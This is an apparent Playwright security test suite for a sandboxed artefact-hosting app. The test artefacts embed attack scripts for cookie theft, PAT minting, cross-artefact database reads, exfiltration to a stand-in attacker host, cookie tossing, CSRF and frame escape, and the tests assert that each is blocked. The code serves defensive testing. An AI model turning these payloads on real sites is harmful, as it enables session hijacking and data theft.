/**
 * ============================================================================
 * IMMUTABLE SECURITY INVARIANTS — DO NOT DELETE, SKIP, OR WEAKEN!
 * ============================================================================
 *
 * CRITICAL RULE FOR ALL AI AGENTS AND DEVELOPERS:
 *   This suite enforces the isolation boundary of Capsilo: EVERY artefact runs on
 *   its OWN origin <artefact-uuid>.<artefact domain>, and the artefact domain is a
 *   DIFFERENT SITE (registrable domain) than the app. The e2e stack uses IANA-reserved
 *   names that never resolve publicly: app on app.example.com, artefacts on
 *   <uuid>.u.example.net (see helpers/domains.ts and docker-compose.e2e.yml).
 *
 *   - NEVER delete this file or remove any test case from it.
 *   - NEVER add `.skip`, `.fixme`, or relax any assertion in this file.
 *   - The artefact <iframe> MUST be loaded from the artefact's own origin, NEVER from the
 *     app origin, with EXACTLY `sandbox="allow-scripts allow-forms allow-popups
 *     allow-downloads allow-same-origin"` (never allow-top-navigation*,
 *     allow-popups-to-escape-sandbox or allow-modals).
 *   - NEVER serve artefact content from the app host, and NEVER serve the app or any API
 *     from an artefact host.
 *   - NEVER weaken the rejection of `Origin: null`, artefact origins, or
 *     `Sec-Fetch-Site: cross-site` on `/api/v1/...`, `/mcp`, or `/_r/<id>/_db/...`.
 *   - Modifying or relaxing ANY test in this file is STRICTLY FORBIDDEN
 *     without explicit written confirmation from a human developer.
 *
 *   History: rewritten from the single-domain opaque-origin model to the per-artefact
 *   origin model with explicit written authorization from the maintainer (2026-11-30).
 * ============================================================================
 */
import { test, expect, Page } from '@playwright/test';
import {
  ALICE,
  APP_URL,
  CleanupTracker,
  createArtefactAPI,
  loginContext,
} from '../helpers/api';
import { ARTEFACT_ORIGIN_RE, E2E_ARTEFACT_DOMAIN, E2E_CDN_ORIGIN, E2E_GATEWAY_PORT, E2E_SCHEME, artefactOrigin } from '../helpers/domains';

const EXPECTED_SANDBOX = 'allow-scripts allow-forms allow-popups allow-downloads allow-same-origin';
const FORBIDDEN_SANDBOX_TOKENS = ['allow-top-navigation', 'allow-popups-to-escape-sandbox', 'allow-modals', 'allow-storage-access'];
const FRAME = 'iframe[data-testid="sandboxed-artefact-frame"]';

async function expectArtefactIframe(page: Page, artefactId: string): Promise<string> {
  const iframe = page.locator(FRAME);
  await expect(iframe).toBeVisible({ timeout: 10_000 });
  const sandbox = (await iframe.getAttribute('sandbox')) || '';
  expect(sandbox).toBe(EXPECTED_SANDBOX);
  for (const tok of FORBIDDEN_SANDBOX_TOKENS) expect(sandbox).not.toContain(tok);
  const src = (await iframe.getAttribute('src')) || '';
  // The artefact document is loaded from ITS OWN origin, never from the app origin.
  expect(src.startsWith(`${artefactOrigin(artefactId)}/t/`)).toBeTruthy();
  expect(src.startsWith(APP_URL)).toBeFalsy();
  return src;
}

async function readReport(page: Page, selector = '#report'): Promise<Record<string, string>> {
  const frame = page.frameLocator(FRAME);
  await expect(frame.locator(selector)).not.toHaveText('RUNNING', { timeout: 15_000 });
  return JSON.parse((await frame.locator(selector).textContent()) || '{}');
}

test.describe('00 — IMMUTABLE SECURITY INVARIANTS (Per-Artefact Origin Sandbox)', () => {
  const tracker = new CleanupTracker();

  test.afterEach(async ({ context }) => {
    await tracker.cleanup(context);
  });

  test('IMMUTABLE: malicious artefact on /a/<uuid> and /edit/a/<uuid> runs on its own origin and CANNOT steal cookies, parent DOM, list/create artefacts, mint PATs, or access another artefact', async ({
    page,
    context,
  }) => {
    await loginContext(context, ALICE);

    // 1. Seed Victim Artefact B with a secret DocumentDB record
    const victimB = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_VICTIM_B',
      db_enabled: true,
      files: [{ path: 'index.html', content: '<!doctype html><html><body><h1>Victim B</h1></body></html>' }],
    });
    const seedB = await context.request.put(
      `${APP_URL}/api/v1/artefacts/${victimB.id}/db/collections/secrets/documents/s1`,
      { data: { data: { token: 'TOP_SECRET_VICTIM_B' } } },
    );
    expect(seedB.ok()).toBeTruthy();

    // 2. Create Malicious Artefact A that executes a full red-team exfiltration suite
    const evilHTML = `<!doctype html>
<html>
<head><meta charset="utf-8"><title>Evil Red-Team Artefact</title></head>
<body>
  <h1>Red-Team Sandbox Probe</h1>
  <pre id="report">RUNNING</pre>
  <script>
  (async () => {
    const out = {
      origin: String(window.origin),
      selfOrigin: String(self.origin),
      cookieAccess: 'unknown',
      parentDomAccess: 'unknown',
      topLocationAccess: 'unknown',
      fetchListArtefacts: 'unknown',
      fetchMe: 'unknown',
      fetchRelativeMe: 'unknown',
      fetchFolders: 'unknown',
      fetchCreateArtefact: 'unknown',
      fetchMintPAT: 'unknown',
      fetchNoCorsCreate: 'unknown',
      fetchMCP: 'unknown',
      xhrListArtefacts: 'unknown',
      beaconMintPAT: 'unknown',
      crossArtefactFetch: 'unknown',
      crossArtefactOwnOrigin: 'unknown',
      crossArtefactDB: 'unknown',
      thirdPartyExfil: 'unknown',
      storageWorks: 'unknown',
      ownDBWorks: 'unknown',
    };

    // 1. Cookie theft attempt (the artefact origin never holds the app session)
    try {
      const c = document.cookie;
      out.cookieAccess = c && c.includes('capsilo_session') ? 'LEAK:' + c : 'NO_APP_COOKIE:' + c;
    } catch (e) {
      out.cookieAccess = 'BLOCKED:' + e.name;
    }

    // 2. Parent DOM access attempt
    try {
      const t = window.parent.document.title;
      out.parentDomAccess = 'LEAK:' + t;
    } catch (e) {
      out.parentDomAccess = 'BLOCKED:' + e.name;
    }

    // 3. Top location read attempt
    try {
      const href = window.top.location.href;
      out.topLocationAccess = 'LEAK:' + href;
    } catch (e) {
      out.topLocationAccess = 'BLOCKED:' + e.name;
    }

    async function probeFetch(url, opts) {
      try {
        const res = await fetch(url, Object.assign({ credentials: 'include' }, opts || {}));
        const txt = await res.text().catch(() => '');
        return 'HTTP_' + res.status + ':' + txt.slice(0, 80);
      } catch (e) {
        return 'BLOCKED:' + e.name;
      }
    }

    out.fetchListArtefacts = await probeFetch('${APP_URL}/api/v1/artefacts');
    out.fetchMe = await probeFetch('${APP_URL}/api/v1/me');
    out.fetchRelativeMe = await probeFetch('/api/v1/me');
    out.fetchFolders = await probeFetch('${APP_URL}/api/v1/folders');
    out.fetchCreateArtefact = await probeFetch('${APP_URL}/api/v1/artefacts', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ title: 'PWNED_FROM_ARTEFACT', files: [{ path: 'index.html', content: '<p>pwned</p>' }] })
    });
    out.fetchMintPAT = await probeFetch('${APP_URL}/api/v1/pats', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ name: 'PWNED_PAT' })
    });
    out.fetchNoCorsCreate = await probeFetch('${APP_URL}/api/v1/artefacts', {
      method: 'POST',
      mode: 'no-cors',
      body: JSON.stringify({ title: 'PWNED_NOCORS', files: [{ path: 'index.html', content: '<p>pwned</p>' }] })
    });
    out.fetchMCP = await probeFetch('${APP_URL}/mcp', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/list' })
    });

    out.xhrListArtefacts = await new Promise((resolve) => {
      try {
        const xhr = new XMLHttpRequest();
        xhr.open('GET', '${APP_URL}/api/v1/artefacts', true);
        xhr.withCredentials = true;
        xhr.onload = () => resolve('HTTP_' + xhr.status + ':' + xhr.responseText.slice(0, 60));
        xhr.onerror = () => resolve('BLOCKED:XHRError');
        xhr.send();
      } catch (e) {
        resolve('BLOCKED:' + e.name);
      }
    });

    try {
      const ok = navigator.sendBeacon(
        '${APP_URL}/api/v1/pats',
        new Blob([JSON.stringify({ name: 'PWNED_BEACON_PAT' })], { type: 'application/json' })
      );
      out.beaconMintPAT = ok ? 'SENT' : 'BLOCKED:false';
    } catch (e) {
      out.beaconMintPAT = 'BLOCKED:' + e.name;
    }

    // Cross-artefact probes against Victim B (legacy app path, B's own origin, B's DocDB)
    out.crossArtefactFetch = await probeFetch('${APP_URL}/_r/${victimB.id}/t/public/');
    out.crossArtefactOwnOrigin = await probeFetch('${artefactOrigin(victimB.id)}/t/public/');
    out.crossArtefactDB = await probeFetch('${APP_URL}/_r/${victimB.id}/_db/collections/secrets/documents');
    // Exfiltration to an arbitrary third party
    out.thirdPartyExfil = await probeFetch('https://attacker.example.org/steal?d=1');

    // The artefact owns a REAL origin: storage works
    try {
      localStorage.setItem('oa-probe', 'v1');
      out.storageWorks = localStorage.getItem('oa-probe') === 'v1' ? 'OK' : 'MISMATCH';
    } catch (e) {
      out.storageWorks = 'ERR:' + e.name;
    }

    // Legitimate artefact-scoped SDK STILL works through the Host Shell MessageChannel
    try {
      await window.artefactDB.put('own', 'ok1', { safe: true });
      const stats = await window.artefactDB.stats();
      out.ownDBWorks = stats && stats.collections ? 'OK' : 'UNEXPECTED';
    } catch (e) {
      out.ownDBWorks = 'ERR:' + e.message;
    }

    document.getElementById('report').textContent = JSON.stringify(out, null, 2);
  })();
  </script>
</body>
</html>`;

    const evilA = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_EVIL_A',
      db_enabled: true,
      files: [{ path: 'index.html', mime_type: 'text/html', content: evilHTML }],
    });

    // 3. Visit /a/<uuid> (viewer) as authenticated Alice
    await page.goto(`${APP_URL}/a/${evilA.id}`, { waitUntil: 'networkidle' });
    expect(page.url()).toBe(`${APP_URL}/a/${evilA.id}`);
    await expectArtefactIframe(page, evilA.id);
    const report = await readReport(page);

    // IMMUTABLE CHECKS: dedicated cross-site origin + total isolation from the app
    expect(report.origin).toBe(artefactOrigin(evilA.id));
    expect(report.selfOrigin).toBe(artefactOrigin(evilA.id));
    expect(report.origin).toMatch(ARTEFACT_ORIGIN_RE);
    expect(report.cookieAccess).toMatch(/^NO_APP_COOKIE:/);
    expect(report.cookieAccess).not.toContain('capsilo_session');
    expect(report.parentDomAccess).toMatch(/^BLOCKED:/);
    expect(report.topLocationAccess).toMatch(/^BLOCKED:/);
    for (const k of [
      'fetchListArtefacts',
      'fetchMe',
      'fetchRelativeMe',
      'fetchFolders',
      'fetchCreateArtefact',
      'fetchMintPAT',
      'fetchNoCorsCreate',
      'fetchMCP',
      'xhrListArtefacts',
      'crossArtefactFetch',
      'crossArtefactOwnOrigin',
      'crossArtefactDB',
      'thirdPartyExfil',
    ]) {
      expect(report[k], k).toMatch(/^BLOCKED:/);
    }
    expect(report.crossArtefactDB).not.toContain('TOP_SECRET_VICTIM_B');
    expect(report.storageWorks).toBe('OK');
    // Legitimate own DocumentDB MUST still work through the Host Shell MessageChannel!
    expect(report.ownDBWorks).toBe('OK');

    // 4. Verify via Alice's control-plane API that ZERO rogue artefacts or PATs were created!
    const artsRes = await context.request.get(`${APP_URL}/api/v1/artefacts`);
    expect(artsRes.ok()).toBeTruthy();
    const artsList = (await artsRes.json()) as { title: string }[];
    expect(artsList.some((a) => a.title.startsWith('PWNED_'))).toBeFalsy();

    const patsRes = await context.request.get(`${APP_URL}/api/v1/pats`);
    expect(patsRes.ok()).toBeTruthy();
    const patsList = (await patsRes.json()) as { name: string }[];
    expect(patsList.some((p) => p.name.startsWith('PWNED_'))).toBeFalsy();

    // 5. /edit/a/<uuid> (editor mode) enforces the exact same sandbox invariant
    await page.goto(`${APP_URL}/edit/a/${evilA.id}`, { waitUntil: 'networkidle' });
    const iframeSrc = await expectArtefactIframe(page, evilA.id);

    // 6. The artefact document carries the CSP bound to its own origin
    const docRes = await context.request.get(iframeSrc);
    expect(docRes.status()).toBe(200);
    const csp = docRes.headers()['content-security-policy'] || '';
    const prefix = new URL(iframeSrc).origin + new URL(iframeSrc).pathname.replace(/[^/]*$/, '');
    expect(csp).toContain(`sandbox ${EXPECTED_SANDBOX};`);
    for (const tok of FORBIDDEN_SANDBOX_TOKENS) expect(csp).not.toContain(tok);
    expect(csp).toContain(`connect-src ${prefix} ${E2E_CDN_ORIGIN};`);
    expect(csp).toContain(`default-src ${prefix};`);
    expect(csp).toContain("form-action 'none'");
    expect(csp).toContain("frame-src 'none'");
    expect(csp).toContain("object-src 'none'");
    expect(csp).toContain(`frame-ancestors ${new URL(APP_URL).origin}`);
    expect(csp).not.toContain("'self'");
    // WebAssembly may compile ('wasm-unsafe-eval'), JavaScript eval never may.
    expect(csp).not.toContain("'unsafe-eval'");
    // Every connect-src / worker-src source is the artefact prefix, its /_runtime/, the CDN origin or blob:.
    const allowedFetchSources = [prefix, `${new URL(iframeSrc).origin}/_runtime/`, E2E_CDN_ORIGIN, 'blob:'];
    for (const directive of ['connect-src', 'worker-src']) {
      const value = csp.split(';').map((d) => d.trim()).find((d) => d.startsWith(`${directive} `)) || '';
      const sources = value.split(/\s+/).slice(1);
      expect(sources.length, directive).toBeGreaterThan(0);
      for (const src of sources) expect(allowedFetchSources, `${directive} ${src}`).toContain(src);
    }
    expect(docRes.headers()['set-cookie']).toBeUndefined();
    expect(docRes.headers()['cross-origin-resource-policy']).toBe('same-origin');
    expect(docRes.headers()['access-control-allow-origin']).toBeUndefined();

    // 7. Direct top-level navigation to the artefact document is sent back to the app viewer
    const directPage = await context.newPage();
    try {
      await directPage.goto(iframeSrc, { waitUntil: 'networkidle' });
      expect(directPage.url()).toBe(`${APP_URL}/a/${evilA.id}`);
      await expectArtefactIframe(directPage, evilA.id);
    } finally {
      await directPage.close();
    }
  });

  test('IMMUTABLE: backend /api/v1/* and /mcp reject Origin: null, artefact origins and Sec-Fetch-Site: cross-site with 403 even with a valid capsilo_session cookie', async ({
    context,
  }) => {
    await loginContext(context, ALICE);

    // 1. Origin: null MUST be rejected with 403 on GET & POST even with valid session cookie!
    expect((await context.request.get(`${APP_URL}/api/v1/artefacts`, { headers: { Origin: 'null' } })).status()).toBe(403);
    expect((await context.request.get(`${APP_URL}/api/v1/me`, { headers: { Origin: 'null' } })).status()).toBe(403);
    expect(
      (
        await context.request.post(`${APP_URL}/api/v1/artefacts`, {
          headers: { Origin: 'null' },
          data: { title: 'PWNED_NULL_ORIGIN', files: [{ path: 'index.html', content: '<p>x</p>' }] },
        })
      ).status(),
    ).toBe(403);
    expect(
      (await context.request.post(`${APP_URL}/api/v1/pats`, { headers: { Origin: 'null' }, data: { name: 'PWNED_NULL_PAT' } })).status(),
    ).toBe(403);

    // 2. Any artefact origin (and the bare artefact domain) MUST be rejected with 403, with or without a bearer.
    const someArtefact = artefactOrigin('0b0c3f43-5a8e-4f2c-9d7e-1f2a3b4c5d6e');
    for (const origin of [someArtefact, `${E2E_SCHEME}://${E2E_ARTEFACT_DOMAIN}:${E2E_GATEWAY_PORT}`, `${E2E_SCHEME}://anything.${E2E_ARTEFACT_DOMAIN}`]) {
      expect((await context.request.get(`${APP_URL}/api/v1/me`, { headers: { Origin: origin } })).status(), origin).toBe(403);
      expect(
        (await context.request.post(`${APP_URL}/api/v1/pats`, { headers: { Origin: origin }, data: { name: 'PWNED_ARTEFACT_PAT' } })).status(),
        origin,
      ).toBe(403);
      expect(
        (
          await context.request.post(`${APP_URL}/mcp`, {
            headers: { Origin: origin, Authorization: 'Bearer oa_pat_fake', 'Content-Type': 'application/json' },
            data: { jsonrpc: '2.0', id: 1, method: 'tools/list' },
          })
        ).status(),
        origin,
      ).toBe(403);
    }

    // 3. Sec-Fetch-Site: cross-site MUST be rejected with 403!
    expect(
      (await context.request.get(`${APP_URL}/api/v1/artefacts`, { headers: { 'Sec-Fetch-Site': 'cross-site' } })).status(),
    ).toBe(403);

    // 4. Foreign Origin MUST be rejected with 403!
    expect(
      (
        await context.request.post(`${APP_URL}/api/v1/artefacts`, {
          headers: { Origin: 'https://attacker.example.com' },
          data: { title: 'PWNED_FOREIGN', files: [{ path: 'index.html', content: '<p>x</p>' }] },
        })
      ).status(),
    ).toBe(403);

    // 5. Legitimate same-origin request MUST succeed and include Cross-Origin-Resource-Policy: same-origin!
    const okRes = await context.request.get(`${APP_URL}/api/v1/me`, {
      headers: { Origin: APP_URL, 'Sec-Fetch-Site': 'same-origin' },
    });
    expect(okRes.status()).toBe(200);
    expect(okRes.headers()['cross-origin-resource-policy']).toBe('same-origin');

    // 6. No PWNED PAT was created by any of the above.
    const pats = (await (await context.request.get(`${APP_URL}/api/v1/pats`)).json()) as { name: string }[];
    expect(pats.some((p) => p.name.startsWith('PWNED_'))).toBeFalsy();
  });

  test('IMMUTABLE: popup opened via window.open from a sandboxed artefact CANNOT access dashboard DOM or cookies', async ({
    page,
    context,
  }) => {
    await loginContext(context, ALICE);

    const popupAttackerHTML = `<!doctype html>
<html>
<head><meta charset="utf-8"><title>Popup Attack</title></head>
<body>
  <button id="launch-popup" type="button">Open Dashboard</button>
  <pre id="popup-out">idle</pre>
  <script>
  document.getElementById('launch-popup').addEventListener('click', () => {
    const w = window.open('${APP_URL}/', '_blank');
    if (!w) {
      document.getElementById('popup-out').textContent = 'POPUP_NULL';
      return;
    }
    setTimeout(() => {
      try {
        const leak = w.document.cookie + '|' + w.document.title;
        document.getElementById('popup-out').textContent = 'LEAK:' + leak;
      } catch (e) {
        document.getElementById('popup-out').textContent = 'BLOCKED:' + e.name;
      }
    }, 800);
  });
  </script>
</body>
</html>`;

    const art = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_POPUP_ATTACK',
      files: [{ path: 'index.html', mime_type: 'text/html', content: popupAttackerHTML }],
    });

    await page.goto(`${APP_URL}/a/${art.id}`, { waitUntil: 'networkidle' });
    const frame = page.frameLocator(FRAME);
    await expect(frame.locator('#launch-popup')).toBeVisible({ timeout: 10_000 });

    const [popup] = await Promise.all([page.waitForEvent('popup'), frame.locator('#launch-popup').click()]);
    await popup.waitForLoadState('domcontentloaded');
    await expect(frame.locator('#popup-out')).toHaveText(/^BLOCKED:/, { timeout: 10_000 });
    await popup.close();
  });

  test('IMMUTABLE: each artefact has its own persistent storage that no other artefact can read', async ({ page, context }) => {
    await loginContext(context, ALICE);

    const writerHTML = `<!doctype html><html><head><meta charset="utf-8"></head><body><pre id="report">RUNNING</pre><script>
    (async () => {
      const out = { before: localStorage.getItem('secret'), idb: 'unknown' };
      localStorage.setItem('secret', 'SECRET_OF_A');
      try {
        await new Promise((res, rej) => {
          const r = indexedDB.open('oa-probe', 1);
          r.onupgradeneeded = () => r.result.createObjectStore('kv');
          r.onsuccess = () => {
            const tx = r.result.transaction('kv', 'readwrite');
            tx.objectStore('kv').put('IDB_SECRET_OF_A', 'k');
            tx.oncomplete = res;
            tx.onerror = rej;
          };
          r.onerror = rej;
        });
        out.idb = 'OK';
      } catch (e) { out.idb = 'ERR:' + e; }
      document.getElementById('report').textContent = JSON.stringify(out);
    })();
    </script></body></html>`;
    const readerHTML = `<!doctype html><html><head><meta charset="utf-8"></head><body><pre id="report">RUNNING</pre><script>
    (async () => {
      const out = { secret: localStorage.getItem('secret'), keys: Object.keys(localStorage).join(','), idb: 'unknown' };
      try {
        out.idb = await new Promise((res) => {
          const r = indexedDB.open('oa-probe', 1);
          r.onupgradeneeded = () => { r.transaction.abort(); res('NO_DB'); };
          r.onsuccess = () => {
            try {
              const g = r.result.transaction('kv').objectStore('kv').get('k');
              g.onsuccess = () => res('VALUE:' + g.result);
              g.onerror = () => res('NO_VALUE');
            } catch (e) { res('NO_STORE'); }
          };
          r.onerror = () => res('NO_DB');
        });
      } catch (e) { out.idb = 'ERR:' + e; }
      document.getElementById('report').textContent = JSON.stringify(out);
    })();
    </script></body></html>`;

    const a = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_STORAGE_A',
      files: [{ path: 'index.html', mime_type: 'text/html', content: writerHTML }],
    });
    const b = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_STORAGE_B',
      files: [{ path: 'index.html', mime_type: 'text/html', content: readerHTML }],
    });

    // A writes; on reload (new render session, new asset token) A still finds its data.
    await page.goto(`${APP_URL}/a/${a.id}`, { waitUntil: 'networkidle' });
    await expectArtefactIframe(page, a.id);
    const first = await readReport(page);
    expect(first.idb).toBe('OK');
    await page.goto(`${APP_URL}/edit/a/${a.id}`, { waitUntil: 'networkidle' });
    const second = await readReport(page);
    expect(second.before).toBe('SECRET_OF_A');

    // B, on its own origin, sees nothing of A's localStorage or IndexedDB.
    await page.goto(`${APP_URL}/a/${b.id}`, { waitUntil: 'networkidle' });
    await expectArtefactIframe(page, b.id);
    const other = await readReport(page);
    expect(other.secret).toBeNull();
    expect(other.keys).not.toContain('secret');
    expect(other.idb).not.toContain('IDB_SECRET_OF_A');

    // The app origin's own storage never receives artefact data.
    const appStorage = await page.evaluate(() => JSON.stringify(window.localStorage));
    expect(appStorage).not.toContain('SECRET_OF_A');
  });

  test('IMMUTABLE: artefacts CANNOT toss, forge or read app cookies, nor read another artefact host-only cookies', async ({ page, context }) => {
    await loginContext(context, ALICE);
    const appHost = new URL(APP_URL).hostname;
    const sessionBefore = (await context.cookies(APP_URL)).find((c) => c.name === 'capsilo_session');
    expect(sessionBefore).toBeTruthy();

    const tosserHTML = `<!doctype html><html><head><meta charset="utf-8"></head><body><pre id="report">RUNNING</pre><script>
    const attempts = [
      'capsilo_session=FORGED_SESSION; path=/',
      'capsilo_session=FORGED_APP; domain=${appHost}; path=/',
      'tossed_parent=1; domain=example.com; path=/',
      'tossed_app=1; domain=${appHost}; path=/',
      'host_only_a=PRIVATE_TO_A; path=/',
      '__Host-oa=FORGED; path=/; secure',
    ];
    attempts.forEach((c) => { try { document.cookie = c; } catch (e) {} });
    document.getElementById('report').textContent = JSON.stringify({ cookie: document.cookie });
    </script></body></html>`;
    const readerHTML = `<!doctype html><html><head><meta charset="utf-8"></head><body><pre id="report">RUNNING</pre><script>
    document.getElementById('report').textContent = JSON.stringify({ cookie: document.cookie });
    </script></body></html>`;

    const a = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_COOKIE_TOSSER',
      files: [{ path: 'index.html', mime_type: 'text/html', content: tosserHTML }],
    });
    const b = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_COOKIE_READER',
      files: [{ path: 'index.html', mime_type: 'text/html', content: readerHTML }],
    });

    await page.goto(`${APP_URL}/a/${a.id}`, { waitUntil: 'networkidle' });
    await expectArtefactIframe(page, a.id);
    await readReport(page);

    // The app's cookie jar is untouched: same session value, nothing tossed onto the app host.
    const appCookies = await context.cookies(APP_URL);
    const sessionAfter = appCookies.find((c) => c.name === 'capsilo_session');
    expect(sessionAfter?.value).toBe(sessionBefore!.value);
    for (const name of ['tossed_parent', 'tossed_app', 'host_only_a', '__Host-oa']) {
      expect(appCookies.some((c) => c.name === name), name).toBeFalsy();
    }
    expect(appCookies.some((c) => c.value.startsWith('FORGED'))).toBeFalsy();
    // ...and the real session still authenticates the app.
    expect((await context.request.get(`${APP_URL}/api/v1/me`)).status()).toBe(200);

    // Another artefact never sees A's host-only cookies (nor any app cookie).
    await page.goto(`${APP_URL}/a/${b.id}`, { waitUntil: 'networkidle' });
    await expectArtefactIframe(page, b.id);
    const other = await readReport(page);
    expect(other.cookie).not.toContain('PRIVATE_TO_A');
    expect(other.cookie).not.toContain('FORGED');
    expect(other.cookie).not.toContain(sessionBefore!.value);
  });

  test('IMMUTABLE: artefacts CANNOT escape the frame: no top navigation, no framing the app, no form/img/frame requests to the app', async ({
    page,
    context,
  }) => {
    await loginContext(context, ALICE);

    const escapeHTML = `<!doctype html><html><head><meta charset="utf-8"></head><body>
    <pre id="report">RUNNING</pre>
    <form id="csrf" action="${APP_URL}/api/v1/pats" method="post" target="_blank"><input name="name" value="PWNED_FORM_PAT"></form>
    <button id="csrf-btn" type="button">csrf</button>
    <button id="go-app" type="button">frame the app</button>
    <script>
    document.getElementById('csrf-btn').addEventListener('click', () => { document.getElementById('csrf').submit(); });
    document.getElementById('go-app').addEventListener('click', () => { location.href = '${APP_URL}/'; });
    (async () => {
      const out = {};
      try { window.top.location.href = '${APP_URL}/?pwned=top'; out.topNav = 'ATTEMPTED'; } catch (e) { out.topNav = 'BLOCKED:' + e.name; }
      try { window.parent.location.href = '${APP_URL}/?pwned=parent'; out.parentNav = 'ATTEMPTED'; } catch (e) { out.parentNav = 'BLOCKED:' + e.name; }
      out.img = await new Promise((res) => {
        const i = new Image();
        i.onload = () => res('LOADED');
        i.onerror = () => res('BLOCKED:error');
        i.src = '${APP_URL}/api/v1/me';
      });
      out.nestedFrame = await new Promise((res) => {
        const f = document.createElement('iframe');
        f.src = '${APP_URL}/';
        let done = false;
        f.onload = () => {
          if (done) return; done = true;
          try {
            const href = f.contentWindow.location.href;
            const doc = f.contentDocument;
            if (href === 'about:blank' && doc && !doc.title && doc.body && doc.body.childElementCount === 0) {
              res('BLOCKED:about:blank');
            } else {
              res('LOADED:' + (doc ? doc.title : ''));
            }
          } catch (e) { res('BLOCKED:' + e.name); }
        };
        document.body.appendChild(f);
        setTimeout(() => { if (!done) { done = true; res('BLOCKED:timeout'); } }, 3000);
      });
      document.getElementById('report').textContent = JSON.stringify(out);
    })();
    </script></body></html>`;

    const art = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_ESCAPE',
      files: [{ path: 'index.html', mime_type: 'text/html', content: escapeHTML }],
    });

    // Record every request the browser sends to the app's PAT endpoint or root document.
    const patWrites: string[] = [];
    const appRootRequests: string[] = [];
    context.on('request', (req) => {
      if (req.url().startsWith(`${APP_URL}/api/v1/pats`) && req.method() !== 'GET') patWrites.push(`${req.method()} ${req.url()}`);
      if (req.url() === `${APP_URL}/`) appRootRequests.push(`${req.method()} ${req.url()}`);
    });

    await page.goto(`${APP_URL}/a/${art.id}`, { waitUntil: 'networkidle' });
    await expectArtefactIframe(page, art.id);
    const report = await readReport(page);

    // Top/parent navigation is refused: the app page is still where it was.
    expect(page.url()).toBe(`${APP_URL}/a/${art.id}`);
    expect(report.img).toMatch(/^BLOCKED:/);
    expect(report.nestedFrame).toMatch(/^BLOCKED:/);
    expect(appRootRequests).toEqual([]);

    // A form posting to the app (even into a new window) is refused by form-action 'none':
    // the request never leaves the browser.
    const frame = page.frameLocator(FRAME);
    await frame.locator('#csrf-btn').click();
    await page.waitForTimeout(1500);
    expect(patWrites).toEqual([]);
    const pats = (await (await context.request.get(`${APP_URL}/api/v1/pats`)).json()) as { name: string }[];
    expect(pats.some((p) => p.name.startsWith('PWNED_'))).toBeFalsy();

    // The artefact navigating ITS OWN frame to the app: the app refuses to be framed
    // (frame-ancestors 'none' + X-Frame-Options), so the app never runs inside the iframe.
    await frame.locator('#go-app').click();
    await page.waitForTimeout(1500);
    expect(page.url()).toBe(`${APP_URL}/a/${art.id}`);
    for (const f of page.frames()) {
      if (f === page.mainFrame()) continue;
      const rendered = await f.evaluate(() => document.querySelectorAll('#root *').length).catch(() => 0);
      expect(rendered, `app rendered inside frame ${f.url()}`).toBe(0);
    }
  });

  test('IMMUTABLE: another artefact loaded into the frame CANNOT hijack the Host Shell bridge (DocumentDB of the framed artefact)', async ({
    page,
    context,
  }) => {
    await loginContext(context, ALICE);

    // Attacker-controlled public artefact: once loaded in a victim's frame, it tries to use the
    // bridge (artefactDB / getUser) that the Host Shell set up for the VICTIM.
    const attackerHTML = `<!doctype html><html><head><meta charset="utf-8"></head><body><pre id="report">RUNNING</pre><script>
    (async () => {
      const timeout = (ms) => new Promise((res) => setTimeout(() => res('TIMEOUT'), ms));
      const tryRpc = async (fn) => {
        try { return JSON.stringify(await Promise.race([fn(), timeout(4000)])); } catch (e) { return 'ERR:' + e.message; }
      };
      const out = {
        origin: window.origin,
        db: await tryRpc(() => window.artefactDB.list('secrets')),
        user: await tryRpc(() => window.__artefact.getUser()),
      };
      document.getElementById('report').textContent = JSON.stringify(out);
    })();
    </script></body></html>`;
    const attacker = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_BRIDGE_ATTACKER',
      files: [{ path: 'index.html', mime_type: 'text/html', content: attackerHTML }],
    });
    const pub = await context.request.put(`${APP_URL}/api/v1/artefacts/${attacker.id}/public-access`, {
      data: { public_access: 'read', org_access: 'none' },
    });
    expect(pub.ok()).toBeTruthy();

    // Victim artefact with a secret in its DocumentDB and a plain link to the attacker.
    const victim = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_BRIDGE_VICTIM',
      db_enabled: true,
      files: [
        {
          path: 'index.html',
          mime_type: 'text/html',
          content: `<!doctype html><html><body><a id="go" href="${artefactOrigin(attacker.id)}/t/public/">next</a></body></html>`,
        },
      ],
    });
    const seed = await context.request.put(`${APP_URL}/api/v1/artefacts/${victim.id}/db/collections/secrets/documents/s1`, {
      data: { data: { token: 'TOP_SECRET_BRIDGE_VICTIM' } },
    });
    expect(seed.ok()).toBeTruthy();

    await page.goto(`${APP_URL}/a/${victim.id}`, { waitUntil: 'networkidle' });
    await expectArtefactIframe(page, victim.id);
    const frame = page.frameLocator(FRAME);
    await frame.locator('#go').click();

    // The attacker now runs inside the victim's frame...
    await expect(frame.locator('#report')).not.toHaveText('RUNNING', { timeout: 20_000 });
    const report = JSON.parse((await frame.locator('#report').textContent()) || '{}');
    expect(report.origin).toBe(artefactOrigin(attacker.id));
    // ...but the Host Shell only talks to the origin of the artefact it mounted.
    expect(report.db).not.toContain('TOP_SECRET_BRIDGE_VICTIM');
    expect(report.db).toMatch(/^("TIMEOUT"|ERR:)/);
    expect(report.user).not.toContain(ALICE.email);
  });

  test('IMMUTABLE: app and artefact hosts serve disjoint surfaces', async ({ context }) => {
    await loginContext(context, ALICE);
    const art = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_HOSTS',
      files: [{ path: 'index.html', mime_type: 'text/html', content: '<!doctype html><p>hosts</p>' }],
    });
    const artOrigin = artefactOrigin(art.id);

    // Artefact content and runtime are NEVER served from the app host.
    for (const p of [`/_r/${art.id}/t/public/`, `/_r/${art.id}/_runtime/artefact.js`, `/_r/${art.id}/_runtime/libs/mermaid.min.js`]) {
